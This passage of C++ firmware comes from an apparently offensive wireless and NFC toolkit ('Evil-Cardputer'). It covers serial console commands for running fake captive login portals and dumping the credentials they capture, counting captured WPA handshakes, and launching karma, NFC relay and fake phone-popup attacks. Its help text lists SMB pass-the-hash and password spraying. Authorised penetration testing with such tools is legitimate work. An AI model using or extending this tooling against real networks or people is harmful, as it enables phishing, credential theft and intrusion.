            if (!rest.length()) Serial.println(F("usage: sd cat <file>"));
            else { File f = SD.open(rest, FILE_READ);
              if (!f) Serial.println("cat: not found: " + rest);
              else { Serial.println("---- " + rest + " ----"); while (f.available()) Serial.write(f.read()); Serial.println("\n---- end ----"); f.close(); } }
          } else if (sub == "rm") {
            if (!rest.length()) Serial.println(F("usage: sd rm <file>"));
            else Serial.println(SD.remove(rest) ? ("removed " + rest) : ("rm failed: " + rest));
          } else if (sub == "mkdir") {
            if (!rest.length()) Serial.println(F("usage: sd mkdir <path>"));
            else Serial.println(SD.mkdir(rest) ? ("mkdir " + rest) : ("mkdir failed: " + rest));
          } else if (sub == "rmdir") {
            if (!rest.length()) Serial.println(F("usage: sd rmdir <path>"));
            else Serial.println(SD.rmdir(rest) ? ("rmdir " + rest) : ("rmdir failed: " + rest));
          } else if (sub == "append" || sub == "write") {
            int sp2 = rest.indexOf(' ');
            if (sp2 < 0) Serial.println("usage: sd " + sub + " <file> <text>");
            else { String path = rest.substring(0, sp2); String text = rest.substring(sp2 + 1);
              if (sub == "write") SD.remove(path);
              File f = SD.open(path, sub == "write" ? FILE_WRITE : FILE_APPEND);
              if (!f) Serial.println(sub + ": cannot open " + path);
              else { f.println(text); f.close(); Serial.println(sub + " ok: " + path + " <= " + text); } }
          } else Serial.println("sd: unknown '" + sub + "' (try: sd help)");
        }
      }
      else if (cmd.startsWith("sd_head ")) {    // V1 sdHexHead: hexdump first [n] bytes (default 256)
        String p = cmd.substring(8); p.trim();
        int nbytes = 256;                        // V1 optional trailing [n]
        int sp = p.lastIndexOf(' ');
        if (sp > 0) { String tail = p.substring(sp + 1); tail.trim();
          bool num = tail.length() > 0; for (size_t i = 0; i < tail.length(); i++) if (!isdigit((unsigned char)tail[i])) { num = false; break; }
          if (num) { nbytes = tail.toInt(); p = p.substring(0, sp); p.trim(); } }
        if (nbytes < 1) nbytes = 1; if (nbytes > 4096) nbytes = 4096;
        if (!p.startsWith("/")) p = "/" + p;
        File f = SD.open(p.c_str());
        if (!f) Serial.printf("open fail: %s\n", p.c_str());
        else { uint8_t buf[64]; int total = 0;
          for (int base = 0; base < nbytes && f.available(); ) {
            int want = nbytes - base; if (want > (int)sizeof buf) want = sizeof buf;
            int rd = f.read(buf, want); if (rd <= 0) break;
            for (int i = 0; i < rd; i += 16) { char ln[80]; int o = snprintf(ln, sizeof ln, "%04x  ", base + i);
              for (int j = 0; j < 16 && i + j < rd; j++) o += snprintf(ln + o, sizeof ln - o, "%02x ", buf[i + j]); Serial.println(ln); }
            base += rd; total += rd; }
          f.close(); Serial.printf("(%d bytes)\n", total); }
      }
      else if (cmd.startsWith("sd_rm ")) { String p = cmd.substring(6); p.trim(); if (!p.startsWith("/")) p = "/" + p;
        Serial.println(storage().remove(p.c_str()) ? "removed" : "remove failed"); }
      else if (cmd == "arp_dump") {             // V1 arp_dump (ino:3857): lwIP ARP cache + gw cross-check
        esp_netif_t* staIf = esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
        struct netif* nif = staIf ? (struct netif*)esp_netif_get_netif_impl(staIf) : nullptr;
        Serial.printf("[ARP] nif=%p\n", (void*)nif);
        int shown = 0;
        for (int i = 0; i < 256; i++) { ip4_addr_t* ip = nullptr; struct netif* en = nullptr; struct eth_addr* ea = nullptr;
          if (etharp_get_entry(i, &ip, &en, &ea) && ip) { Serial.printf("[ARP]  entry %d: %s\n", i, ipaddr_ntoa((ip_addr_t*)ip)); shown++; } }
        Serial.printf("[ARP] %d stable entry(ies)\n", shown);
        IPAddress gw = WiFi.gatewayIP();
        ip4_addr_t t; IP4_ADDR(&t, gw[0], gw[1], gw[2], gw[3]);
        struct eth_addr* e1 = nullptr; const ip4_addr_t* p1 = nullptr;
        struct eth_addr* e2 = nullptr; const ip4_addr_t* p2 = nullptr;
        Serial.printf("[ARP] find gw %s NULL=%d  nif=%d\n", gw.toString().c_str(),
                      etharp_find_addr(NULL, &t, &e1, &p1),
                      nif ? etharp_find_addr(nif, &t, &e2, &p2) : -99);
      }
      else if (cmd == "list_handshakes") {      // V1: count captured handshakes/PMKID
        int n = 0; File d = SD.open("/evil/handshakes");
        if (d) { File f; while ((f = d.openNextFile())) { n++; f.close(); } d.close(); }
        Serial.printf("Handshakes/PMKID captured: %d\n", n);
      }
      else if (cmd == "scan_results") {         // V1: print the last WiFi scan (netStore)
        NetStore& ns = netStore();
        if (ns.empty()) Serial.println(F("No scan yet (run 'scan_wifi')"));
        else if (s_jsonOut) { Serial.print("[");
          for (int i = 0; i < ns.count() && i < 30; i++) { const NetEntry& e = ns.at(i); String nm = e.ssid; nm.replace("\\","\\\\"); nm.replace("\"","\\\"");
            Serial.printf("%s{\"i\":%d,\"ssid\":\"%s\",\"rssi\":%d,\"ch\":%d}", i ? "," : "", i, nm.c_str(), (int)e.rssi, (int)e.channel); }
          Serial.println("]"); }
        else { for (int i = 0; i < ns.count() && i < 30; i++) { const NetEntry& e = ns.at(i); Serial.printf("%2d %-24s rssi=%d ch=%d\n", i, e.ssid.c_str(), (int)e.rssi, (int)e.channel); } }
      }
      // ---- config-set commands (V1 portal/wifi/wigle writers) ----
      else if (cmd.startsWith("change_ssid ")) { String v = cmd.substring(12); v.trim(); if (v.length()) { storage().cfgSetStr("portal_ssid", v); Serial.printf("SSID set: %s\n", v.c_str()); } else Serial.println(F("Usage: change_ssid <name>")); }
      else if (cmd.startsWith("set_portal_password ")) { String v = cmd.substring(20); v.trim(); if (v.length() >= 8 || v.length() == 0) { storage().cfgSetStr("portal_pass", v); Serial.printf("Portal password set (%d chars)\n", v.length()); } else Serial.println(F("Password >=8 chars or empty")); }
      else if (cmd == "set_portal_open") { storage().cfgSetStr("portal_pass", ""); Serial.println(F("Portal set OPEN (no password)")); }
      else if (cmd == "clone_ssid") { String s = WiFi.SSID(); if (s.length()) { storage().cfgSetStr("portal_ssid", s); Serial.printf("Cloned SSID: %s\n", s.c_str()); } else Serial.println(F("Not connected; nothing to clone")); }
      else if (cmd.startsWith("detail_ssid")) {   // V1 ino:4099: detail of the i-th scanned network (netStore)
        int i = cmd.length() > 12 ? cmd.substring(12).toInt() : -1;
        NetStore& ns = netStore();
        if (i < 0 || i >= ns.count()) Serial.println(F("detail_ssid: index out of range (run scan_wifi first)"));
        else { const NetEntry& e = ns.at(i);
          char mac[18]; snprintf(mac, sizeof mac, "%02X:%02X:%02X:%02X:%02X:%02X", e.bssid[0], e.bssid[1], e.bssid[2], e.bssid[3], e.bssid[4], e.bssid[5]);
          static const char* kSec[] = {"Open", "WEP", "WPA", "WPA2", "WPA/WPA2", "WPA2-EAP", "WPA3", "WPA2/WPA3", "WAPI"};
          const char* sec = e.enc < 9 ? kSec[e.enc] : "?";
          Serial.println(F("------Wifi-Info----"));
          Serial.println("SSID: " + (e.ssid.length() > 0 ? e.ssid : String("N/A")));
          Serial.println("Channel: " + String(e.channel));
          Serial.println("Security: " + String(sec));
          Serial.println("Signal: " + String(e.rssi) + " dBm");
          Serial.println("MAC: " + String(mac));
          Serial.println(F("-------------------"));
        }
      }
      else if (cmd == "list_portal") {            // V1 ino:4120: list /evil/sites/*.html
        File root = SD.open("/evil/sites"); int n = 0;
        Serial.println(F("Available portals:"));
        if (root) { for (File f = root.openNextFile(); f; f = root.openNextFile()) {
          if (!f.isDirectory()) { String fn = f.name(); if (fn.endsWith(".html")) { Serial.printf("%d: %s\n", n, fn.c_str()); n++; } } f.close(); }
          root.close(); }
      }
      else if (cmd.startsWith("change_portal")) {  // V1 ino:4141: pick the i-th /evil/sites/*.html
        int idx = cmd.length() > 13 ? cmd.substring(14).toInt() : -1;
        File root = SD.open("/evil/sites"); int n = 0; String chosen;
        if (root) { for (File f = root.openNextFile(); f; f = root.openNextFile()) {
          if (!f.isDirectory()) { String fn = f.name(); if (fn.endsWith(".html")) { if (n == idx) chosen = String("/evil/sites/") + fn; n++; } } f.close(); }
          root.close(); }
        if (chosen.length()) { storage().cfgSetStr("portal_file", chosen.c_str()); Serial.printf("Portal changed to: %s\n", chosen.c_str()); }
        else Serial.println(F("change_portal: index out of range"));
      }
      else if (cmd == "check_credentials") {       // V1 ino:4144: dump captured credentials
        int n = 0;
        Serial.println(F("------Credentials----"));
        storage().forEachLine("/evil/credentials.txt", [&](const String& l) -> bool { Serial.println(l); n++; return true; });
        if (n == 0) Serial.println(F("(none captured)"));
        Serial.println(F("-------------------"));
      }
      else if (cmd == "monitor_status") {          // V1 ino:4146: live monitoring status block
        int creds = 0; storage().forEachLine("/evil/credentials.txt", [&](const String&) -> bool { creds++; return true; });
        Serial.println(F("-------------------"));
        Serial.printf("AP clients: %d\n", WiFi.softAPgetStationNum());
        Serial.printf("Credentials: %d\n", creds);
        Serial.printf("STA: %s\n", WiFi.status() == WL_CONNECTED ? WiFi.localIP().toString().c_str() : "not connected");
        Serial.printf("Heap: %uK free (min %uK)\n", (unsigned)(ESP.getFreeHeap() / 1024), (unsigned)(ESP.getMinFreeHeap() / 1024));
        Serial.println(F("-------------------"));
      }
      else if (cmd.startsWith("set_wigle ")) {   // V1 'apiname:token' (colon) OR 'user token' (space)
        String v = cmd.substring(10); v.trim();
        int sp = v.indexOf(' '); int cp = v.indexOf(':');
        int cut = (sp > 0) ? sp : cp;   // prefer space form; else V1 colon form
        if (cut > 0) { storage().cfgSetStr("wigle_user", v.substring(0, cut)); String tok = v.substring(cut + 1); tok.trim(); storage().cfgSetStr("wigle_token", tok.c_str()); Serial.println(F("Wigle credentials saved")); }
        else Serial.println(F("Usage: set_wigle apiname:token"));
      }
      else if (cmd.startsWith("wifi_connect")) {   // V1 ino:3810: block <=15s with dots, print IP/fail
        String v = cmd.length() > 12 ? cmd.substring(13) : String(""); v.trim();
        int sp = v.indexOf(' ');
        String ss = sp < 0 ? v : v.substring(0, sp); ss.trim();
        String pw = sp < 0 ? String("") : v.substring(sp + 1);
        if (ss.length() == 0) Serial.println(F("Usage: wifi_connect <ssid> [password]"));
        else {
          storage().cfgSetStr("wifi_ssid", ss.c_str()); storage().cfgSetStr("wifi_pass", pw.c_str());
          Serial.printf("[WiFi] Connecting to '%s'...\n", ss.c_str());
          wifiJoin(ss.c_str(), pw.c_str());   // drops a stale/pending attempt first
          uint32_t t0 = millis();
          while (WiFi.status() != WL_CONNECTED && millis() - t0 < 15000) { delay(250); Serial.print('.'); kernelPumpBackground(); }
          Serial.println();
          if (WiFi.status() == WL_CONNECTED) { radio().setLinkWanted(true); Serial.printf("[WiFi] Connected. IP: %s\n", WiFi.localIP().toString().c_str()); }
          else Serial.println(F("[WiFi] Failed/timeout."));
        }
      }
      // ---- module-launch aliases (V1 'launch by name'; exact registry labels) ----
      else if (cmd == "sae")            { kernelRequestModule("WPA3 SAE");             Serial.println(F("[RUN] WPA3 SAE (then: sae check | sae flood ..)")); }
      else if (cmd == "scan_wifi")      { kernelRequestModule("Scan WiFi");            Serial.println(F("[RUN] Scan WiFi")); }
      else if (cmd.startsWith("select_network")) { String a = cmd.length() > 14 ? cmd.substring(15) : String(""); a.trim(); kernelRequestModule("Select Network", a.c_str()); Serial.println(F("[RUN] Select Network")); }
      else if (cmd == "probe_attack")   { kernelRequestModule("Probe Attack");         Serial.println(F("[RUN] Probe Attack")); }
      else if (cmd == "probe_sniffing") { kernelRequestModule("Probe Sniffing");       Serial.println(F("[RUN] Probe Sniffing")); }
      else if (cmd == "karma_auto")     { kernelRequestModule("Karma Auto");           Serial.println(F("[RUN] Karma Auto")); }
      else if (cmd == "start_portal")   { kernelRequestModule("Start Captive Portal"); Serial.println(F("[RUN] Start Captive Portal")); }
      else if (cmd == "stop_portal")    { kernelRequestModule("Stop Captive Portal");  Serial.println(F("[RUN] Stop Captive Portal")); }
      else if (cmd == "ciw_start")      { kernelRequestModule("CIW Zeroclick");        Serial.println(F("[RUN] CIW Zeroclick")); }
      else if (cmd == "mjpeg_list" || cmd.startsWith("mjpeg")) { String a = cmd.startsWith("mjpeg ") ? cmd.substring(6) : String(""); a.trim(); kernelRequestModule("CCTV Toolkit", a.c_str()); Serial.println(F("[RUN] CCTV Toolkit")); }
      else if (cmd == "cast_reset_videos" || cmd.startsWith("castv2")) { String a = cmd.startsWith("castv2 ") ? cmd.substring(7) : String(""); a.trim(); kernelRequestModule("Casting Chrome", a.c_str()); Serial.println(F("[RUN] Casting Chrome")); }
      else if (cmd.startsWith("tag ") || cmd == "tag") { String a = cmd.length() > 4 ? cmd.substring(4) : String(""); a.trim(); kernelRequestModule("TagTinker ESL", a.c_str()); Serial.println(F("[RUN] TagTinker ESL")); }
      else if (cmd == "nfcb" || cmd.startsWith("nfcb ")) {   // V1 headless Calypso/ISO-B console
        calypsoSerialConsole(cmd.length() > 4 ? cmd.substring(5) : String(""));
      }
      else if (cmd == "relayb")         { relaySerialConsole(""); }        // V1 NFC relay side B (blocking; in-loop 'relaystop' breaks)
      else if (cmd == "relaystop")      { relaySerialConsole("stop"); }
      else if (cmd == "relaylog clear") { relaySerialConsole("log clear"); }
      else if (cmd == "relaylog")       { relaySerialConsole("log"); }
      else if (cmd.startsWith("vcard")) { relaySerialConsole(cmd); }       // vcard<N> emulate profile N
      else if (cmd.startsWith("wigle_up")) { String a = cmd.length() > 8 ? cmd.substring(9) : String(""); a.trim(); kernelRequestModule("Wigle", a.c_str()); Serial.println(F("[RUN] Wigle (upload)")); }
      else if (cmd == "wdstat") { wardrivingStatPrint(); }   // V1 live counters (global mirror)
      else if (cmd == "help") {   // V1 ino:4190 full manual, byte-faithful
        Serial.println(F("===================== Evil-Cardputer serial ====================="));
        Serial.println(F("HOW TO USE: type ONE command below, then press Enter. The reply"));
        Serial.println(F("prints right here. Words in <..> are values YOU fill in; [..] is"));
        Serial.println(F("optional. Some tools are their own console with extra commands:"));
        Serial.println(F("type the name + ' help', e.g.  nfc help   smb_test   tag help"));
        Serial.println(F("NEW HERE? try:  sysinfo   (device status) ->  scan_wifi   (see"));
        Serial.println(F("networks) ->  nfc search   (read a card on the Cap NFC HAT)."));
        Serial.println(F("Only use the attack tools on gear you are allowed to test."));
        Serial.println(F("-----------------------------------------------------------------"));
        Serial.println(F("[AUTOMATION / NAV]  drive the Cardputer's screen over serial"));
        Serial.println(F("  up|down|left|right|ok|enter|back - inject navigation"));
        Serial.println(F("  key <1-255>              - inject one ASCII/key code"));
        Serial.println(F("  menu                     - list menu functions (index, cursor)"));
        Serial.println(F("  run <index>              - run a menu function by index"));
        Serial.println(F("  search <q> / search_clear - filter menu, then up/down/run"));
        Serial.println(F("[SYSTEM & STATE]"));
        Serial.println(F("  ping                     - pong"));
        Serial.println(F("  sysinfo                  - board/heap/PSRAM/uptime/WiFi"));
        Serial.println(F("  state                    - inMenu/op/cursor/name"));
        Serial.println(F("  json on|off              - structured JSON output"));
        Serial.println(F("  brightness set <0-255>   - screen brightness"));
        Serial.println(F("  reboot                   - restart the device"));
        Serial.println(F("[ATTACKS] (launch by name)"));
        Serial.println(F("  crack_ntlm deauth beacon_spam handshake evil_twin"));
        Serial.println(F("  responder cctv_scan scan_hosts scan_full wardrive karma_auto"));
        Serial.println(F("[WIFI / PORTAL]  scan, join, and run a fake login page"));
        Serial.println(F("  scan_wifi / scan_results / select_network <i> / detail_ssid <i>"));
        Serial.println(F("  wifi_connect <ssid> [pw] / wifi_status / wifi_disconnect"));
        Serial.println(F("  change_ssid <name> / set_ssid <name> / set_password <pw> / set_mac <mac>"));
        Serial.println(F("  set_portal_password <pw> / set_portal_open"));
        Serial.println(F("  clone_ssid / start_portal / stop_portal / list_portal"));
        Serial.println(F("  change_portal <i> / check_credentials / monitor_status / list_handshakes"));
        Serial.println(F("[GPS / CCTV]"));
        Serial.println(F("  gps_status"));
        Serial.println(F("  mjpeg_list / mjpeg <index|url>  - view CCTV MJPEG stream"));
        Serial.println(F("[CASTING] (Chromecast / Cast v2)"));
        Serial.println(F("  castv2 <ip> [videoId]    - cast a YouTube video to a TV"));
        Serial.println(F("  cast_reset_videos        - reset the SD preset video list"));
        Serial.println(F("[HW I/O] (Grove G1=1, G2=2)"));
        Serial.println(F("  gpio mode|read|write <pin> ... / adc <pin> / pwm <pin> <duty> [freq]"));
        Serial.println(F("  led <r> <g> <b> | led off"));
        Serial.println(F("[PROBES]  WiFi probe-request capture / karma replay"));
        Serial.println(F("  probe_attack / stop_probe_attack"));
        Serial.println(F("  probe_sniffing / stop_probe_sniffing"));
        Serial.println(F("  list_probes / select_probes <i> / karma_auto"));
        Serial.println(F("[NFC RELAY] (Cap NFC)"));
        Serial.println(F("  relayb                   - start relay side B"));
        Serial.println(F("  vcard<N>                 - emulate card profile N"));
        Serial.println(F("  relaystop                - stop relay/emulation"));
        Serial.println(F("  relaylog [clear]         - show or clear the relay log"));
        Serial.println(F("[CIW zeroclick]  push fake update/pairing popups to phones"));
        Serial.println(F("  ciw_start / ciw_stop / ciw_status"));
        Serial.println(F("[TagTinker ESL]  electronic shelf-label (price tag) control"));
        Serial.println(F("  tag blink|blink_alert|debug|page <N>"));
        Serial.println(F("  tag led <BARCODE> [s] / tag text <BARCODE> msg"));
        Serial.println(F("  tag rawsend N HH HH.. / tag help"));
        Serial.println(F("[SMB EXPLORER]  browse/attack Windows file shares (paths use \\)"));
        Serial.println(F("  smb_discover             - ARP sweep /24 + 445 probe -> hosts"));
        Serial.println(F("  smb_test [ip] [guest]    - neg/auth/enum/list-root pipeline"));
        Serial.println(F("  smb_ls <ip> <share> [path]      - list one directory"));
        Serial.println(F("  smb_get <ip> <share> <path>     - download a file to SD"));
        Serial.println(F("  smb_login <ip> <share> <user> <pass> [path] - credentialed login"));
        Serial.println(F("  smb_pth <ip> <user> <nthash32> [share]      - pass-the-hash login"));
        Serial.println(F("  smb_spray <ip> [share]   - spray SD creds wordlist (NTLMv2)"));
        Serial.println(F("  smb_enum <ip> [user] [pass] - enum4linux: domain/SID, pwd+lockout policy, users"));
        Serial.println(F("  smb_seed [force]         - write common SMB user/pass lists to SD"));
        Serial.println(F("  smb_report [ip]          - recon + R/W access matrix -> SD"));
        Serial.println(F("  smb_write <ip> <share> [path]   - write-access test (active)"));
        Serial.println(F("  smb_spider <ip> <share> [path]  - recursive tree+loot -> SD"));
        Serial.println(F("  smb_mirror <ip> <share> [path]  - recursive download -> SD"));
        Serial.println(F("[CONFIG / SD]"));
        Serial.println(F("  config_get [key]         - print config.txt (all, or one key)"));
        Serial.println(F("  config_set <key> <value> - write one key in /evil/config/config.txt"));
        Serial.println(F("  arp_dump                 - dump the live ARP table"));
        Serial.println(F("  sd_head <path> [n]       - hexdump first n bytes of an SD file"));
        Serial.println(F("  sd_rm <path>             - delete an SD file"));
        Serial.println(F("  sd ls [path]             - list an SD directory (default /)"));
        Serial.println(F("  sd cat <file>            - print an SD file"));
        Serial.println(F("  sd append <file> <text>  - add a line to an SD file"));
        Serial.println(F("  sd write <file> <text>   - overwrite an SD file with one line"));
        Serial.println(F("  sd rm|mkdir|rmdir <path> - delete file / make or remove a dir"));
        Serial.println(F("  set_wigle apiname:token  - save Wigle API creds to SD"));
        Serial.println(F("[NFC / BLE CONSOLES]  (type '<name> help' for subcommands)"));
        Serial.println(F("  nfc <cmd>       - mini-PM3 HF: search/read/mfc/emv/ul/desfire/apdu/raw/reg/field"));
        Serial.println(F("  nfcb <cmd>      - Calypso/ISO-B debug: strategies/dump/decode/scan/apdu/reg"));
        Serial.println(F("  chameleon <cmd> - ChameleonUltra over BLE: connect/scan/dump/emulate/lfclone"));
        Serial.println(F("  st25 <cmd>      - ST25TB/SRI: read/write/restore/tear (recharge PoC)"));
        Serial.println(F("  ir <cmd>        - IR TX (GPIO44): nec/necext/samsung/sirc/rc5/raw/file/power/dazzle/add/ls"));
        Serial.println(F("  drone <cmd>     - Drone RemoteID passive detect (OpenDroneID): wifi/ble/list"));
        Serial.println(F("  csa <cmd>       - CSA channel-switch attack: csa <bssid> <ch> [ssid]"));
        Serial.println(F("  sae <cmd>       - WPA3/SAE: sae check | sae flood <bssid> <ch>"));
        Serial.println(F("  version                  - firmware version"));
        Serial.println(F("================================================================="));
      }
      // Not a global command: offer it to the running module's serial console.
      else if (s_activeModule && s_activeModule->onSerial(cmd.c_str())) { /* handled by module */ }
    } else if (s_cmd.length() < 158) {
      s_cmd += c;
    }
  }
  return Nav::NONE;
}

void Kernel::drawMenu() {
  board().display->newScreen();
  if (s_menu) s_menu->draw();
}

void Kernel::runModule(int index, const char* launchArg) {
  Display& d = *board().display;
  d.newScreen();
  d.setTransientBuffer(false);   // modules keep their canvas across frames
  d.endBuffer();   // free the menu's off-screen canvas before the module gets the heap
  s_launchArg = launchArg ? launchArg : "";   // visible via kernelLaunchArg() in enter()
  if (index < 0 || index >= s_countAll) { drawMenu(); return; }   // s_countAll: visible + menu-hidden (Download /evil)
  const char* nm = s_labels[index];

  // Capability pre-check (cached): refuse cleanly if the board cannot meet it. Uses s_gateCaps
  // (board caps + LittleFS-as-storage), matching the menu filter, so a listed module always runs.
  if ((s_caps[index] & ~s_gateCaps) != 0) {
    drawStatus(d, "N/A", "capability missing", nm, color::Red);
    delay(1200);
    drawMenu();
    return;
  }
  // Heap pre-check BEFORE constructing (cached budget): refuse instead of
  // OOM-crashing while building the module or inside enter().
  uint32_t need = (uint32_t)s_budget[index] * 1024u;
  uint32_t h0 = ESP.getFreeHeap();
  if (h0 < need) {
    char b[40];
    snprintf(b, sizeof(b), "%uK free / need %uK",
             (unsigned)(h0 / 1024), (unsigned)s_budget[index]);
    drawStatus(d, "Low memory", b, "reboot to free RAM", color::Red);
    delay(1500);
    drawMenu();
    return;
  }

  // Build the module now (lazy); it lives only for this run and is freed below.
  // Diagnostic: time build+enter() so a "slow to open" feature names itself + its ms
  // on serial (user: "lenteur quand je rentre dans certaines fonctionnalites").
  uint32_t s_tLaunch = millis();
  s_bcHeap = ESP.getFreeHeap();
  strncpy(s_bcName, nm ? nm : "?", sizeof(s_bcName) - 1); s_bcName[sizeof(s_bcName) - 1] = 0;
  s_bcMagic = kBcLive;
  Module* mp = s_factory[s_slot[index]]();   // menu index -> registry factory index (menu is caps-filtered)
  if (!mp) {
    s_bcMagic = 0;
    drawStatus(d, "Low memory", "alloc failed", nm, color::Red);
    delay(1500);
    drawMenu();
    return;
  }
  Module& m = *mp;

  Context ctx{d, Nav::NONE, board().caps, 0};
  ctx.fn = board().input->modFn();
  ctx.ctrl = board().input->modCtrl();
  // Auto-buffer (flicker-free) for EVERY module, radio screens included. The decision of
  // whether the ~30K adaptive 8bpp canvas actually fits is deferred to beginBuffer, which
  // runs on the first clear() AFTER enter() has brought any radio up - so it sees the real
  // steady-state heap and only allocates when >=FLOOR stays free (else the module renders
  // direct, no OOM). Enabling it here just arms that lazy path; it costs nothing when the
  // canvas can't fit. (The earlier menu-time heap prediction wrongly refused radio modules
  // like IMSI whose worst-case budget never actually coexists with the canvas.)
  d.setAutoBuffer(!m.needsNetHeap());   // TLS modules render direct: keep the big contiguous block for the mbedTLS handshake
  if (!m.enter(ctx)) {
    s_bcMagic = 0;
    d.setAutoBuffer(true);   // re-enable flicker-free menu after a heavy module's failed enter()
    d.setTransientBuffer(true);
    drawStatus(d, "Unavailable", "can't start (no HW / board support?)", nm, color::Red);
    delay(1200);
    delete mp;
    board().input->setTextMode(false);   // in case enter() armed text mode before failing
    drawMenu();
    return;
  }

  Serial.printf("[KERN] launch '%s' build+enter = %lu ms\n", nm ? nm : "?", (unsigned long)(millis() - s_tLaunch));
  s_forceHome = false;   // clear any stale 'home' issued at the menu, else this module would exit at once
  s_activeModule = &m;   // route unrecognised serial lines to this module's console
  Input* in = board().input;
  for (;;) {
    in->update();
    ctx.nav = in->next();
    ctx.key = in->nextChar();   // raw typed char for keyboard-rich modules
    ctx.fn = in->modFn();       // held modifiers this frame (Fn+key / Ctrl+key combos)
    ctx.ctrl = in->modCtrl();
    if (!ctx.key && s_injKey) { ctx.key = s_injKey; s_injKey = 0; }  // serial-injected key
    int rq; Nav sn = pollSerial(rq);
    if (sn != Nav::NONE) ctx.nav = sn;   // serial can drive/exit a module too
    if (s_webNav != Nav::NONE) { ctx.nav = s_webNav; s_webNav = Nav::NONE; }  // /nav-input remote
    if (ctx.nav != Nav::NONE) d.maybeNewScreen(ctx.nav == Nav::SELECT || ctx.nav == Nav::BACK);
    kernelPumpBackground();   // keep the global captive portal answering while in a module
    if (s_forceHome) { s_forceHome = false; break; }   // 'home' serial cmd: unconditional exit
    if (m.loop(ctx) == Tick::DONE) break;
    d.present();   // commit a drawn-but-unflushed frame (banded/full canvas safety net)
    delay(5);
  }
  m.exit(ctx);
  s_bcMagic = 0;
  s_activeModule = nullptr;   // module gone: stop routing serial to it
  delete mp;
  in->setTextMode(false);   // safety net: a module must never leave the menu in text mode
  d.endBuffer();            // drop any module canvas, then re-enable the flicker-free menu
  d.setAutoBuffer(true);
  d.setTransientBuffer(true);

  // Leak post-check: teardown + destruction must return the heap (minus small
  // fragmentation). Measured against the pre-construction baseline.
  uint32_t h1 = ESP.getFreeHeap();
  // A running global portal keeps its ~47K; so does a LIVE STA link the arbiter now leaves up
  // on release() (so a joined network stays connected) - neither is a leak.
  if (h1 + 512 < h0 && !kernelBackgroundActive() && WiFi.localIP() == IPAddress(0, 0, 0, 0)) {
    Serial.printf("[LEAK] %s left %d bytes unfreed\n", nm, (int)(h0 - h1));  // ~47K on purpose
  }

  // V1 runByName chain: a module asked to launch another (e.g. Scan Hosts -> SSH
  // Shell / Web Crawler on the picked host, or a geofence zone action). Run it now
  // with its argument, then fall through to the menu. Sequential, so no re-entrancy
  // beyond the normal single-module-alive invariant.
  if (s_chainReq >= 0) {
    // This is a recursive self-call (not a tail call: `arg`'s destructor runs after it returns), so a
    // chain CYCLE (A->B->A...) would grow the stack without bound and panic. Legitimate chains are
    // 1-2 deep (Scan Hosts -> SSH Shell, a geofence action); cap the depth and bail to the menu.
    static int s_chainDepth = 0;
    if (s_chainDepth >= 8) { s_chainReq = -1; s_chainArg = ""; Serial.println("[CHAIN] depth limit reached -> menu"); drawMenu(); return; }
    int nx = s_chainReq; s_chainReq = -1;
    String arg = s_chainArg; s_chainArg = "";
    s_chainDepth++;
    runModule(nx, arg.c_str());
    s_chainDepth--;
    return;
  }
  drawMenu();
}

// ---- Module help overlay (the 'I' key): word-wrapped, scrollable, reads text from flash ----
static void showModuleHelp(Display& d, const char* title, const char* text) {
  Input& in = *board().input;
  const int W = d.width(), H = d.height();
  const float ts   = (H >= 200) ? 1.8f : 1.5f;     // readable body text
  const int lineH  = (int)(8.0f * ts) + 3;
  const int margin = (int)(5 * ts);
  const int charW  = (int)(6.0f * ts);             // approx glyph advance
  int maxCh = (W - 2 * margin) / (charW > 0 ? charW : 6); if (maxCh < 8) maxCh = 8; if (maxCh > 63) maxCh = 63;
  const int tbH    = taskbarH(d) + 2;
  const int footH  = lineH + 2;

  // Wrap into visual lines (pointers into the flash string, no copy).
  // kind: 0 = body text, 1 = divider rule, 2 = section header (WHAT/USE/WHEN/WHY, coloured).
  struct Seg { const char* p; int len; uint8_t kind; };
  static const int MAXL = 160;
  Seg lines[MAXL]; int nlines = 0;
  const char* p = text ? text : "";
  bool atPara = true;                                   // at the start of a \n-delimited paragraph
  while (*p && nlines < MAXL) {
    bool isHdr = false;
    if (atPara) {
      static const char* const TAGS[] = { "WHAT", "USE", "WHEN", "WHY" };
      for (int t = 0; t < 4; t++) { int L = (int)strlen(TAGS[t]);
        if (strncmp(p, TAGS[t], L) == 0 && (p[L] == ':' || p[L] == ' ')) { isHdr = true; break; } }
      if (isHdr && nlines > 0 && nlines < MAXL - 1) { lines[nlines].p = nullptr; lines[nlines].len = 0; lines[nlines].kind = 1; nlines++; }  // divider before a section
    }
    const char* start = p; int col = 0; const char* lastSpace = nullptr; const char* scan = p;
    while (*scan && *scan != '\n' && col < maxCh) { if (*scan == ' ') lastSpace = scan; ++scan; ++col; }
    const char* end;
    if (*scan == '\n' || *scan == 0) end = scan;
    else end = (lastSpace && lastSpace > start) ? lastSpace : scan;   // break on last space
    lines[nlines].p = start; lines[nlines].len = (int)(end - start); lines[nlines].kind = (uint8_t)(isHdr ? 2 : 0); nlines++;
    atPara = (*end == '\n');
    if (*end == '\n' || *end == ' ') p = end + 1; else p = end;
    if (*end == 0) break;
  }

  const int bodyY = tbH + 2;
  const int rows  = (H - bodyY - footH) / lineH;
  int top = 0; bool redraw = true;
  char buf[64];
  for (;;) {
    if (redraw) {
      d.clear(theme().menuBg);
      // --- header strip: themed bar + round "i" info badge + title + Orange accent rule ---
      d.fillRect(0, 0, W, tbH, theme().taskbarBg);
      d.fillRect(0, tbH - 2, W, 2, color::Orange);                       // accent rule
      int badgeR = (int)(3.5f * ts); if (badgeR < 4) badgeR = 4;
      int badgeCx = margin + badgeR, badgeCy = (tbH - 2) / 2;
      d.fillCircle(badgeCx, badgeCy, badgeR, color::Cyan);
      float badgeTs = (H >= 200) ? 1.4f : 1.1f;
      d.setText(color::Black, color::Cyan, badgeTs);
      d.text(badgeCx - d.textWidth("i") / 2, badgeCy - d.fontHeight() / 2, "i");
      d.setText(color::White, theme().taskbarBg, (H >= 200) ? 1.6f : 1.3f);
      d.text(badgeCx + badgeR + (int)(4 * ts), 2, title ? title : "");   // title after the badge
      // --- body: dividers as a rule, section tags (WHAT/USE/WHEN/WHY) as Orange chips, body text ---
      for (int r = 0; r < rows && top + r < nlines; r++) {
        int li = top + r, yy = bodyY + r * lineH;
        if (lines[li].kind == 1) {                                       // divider rule
          d.fillRect(margin, yy + lineH / 2, W - 2 * margin - 6, 1, color::DarkGray);
          continue;
        }
        int n = lines[li].len; if (n > 63) n = 63;
        memcpy(buf, lines[li].p, n); buf[n] = 0;
        if (lines[li].kind == 2) {                                       // section header -> chip + rest
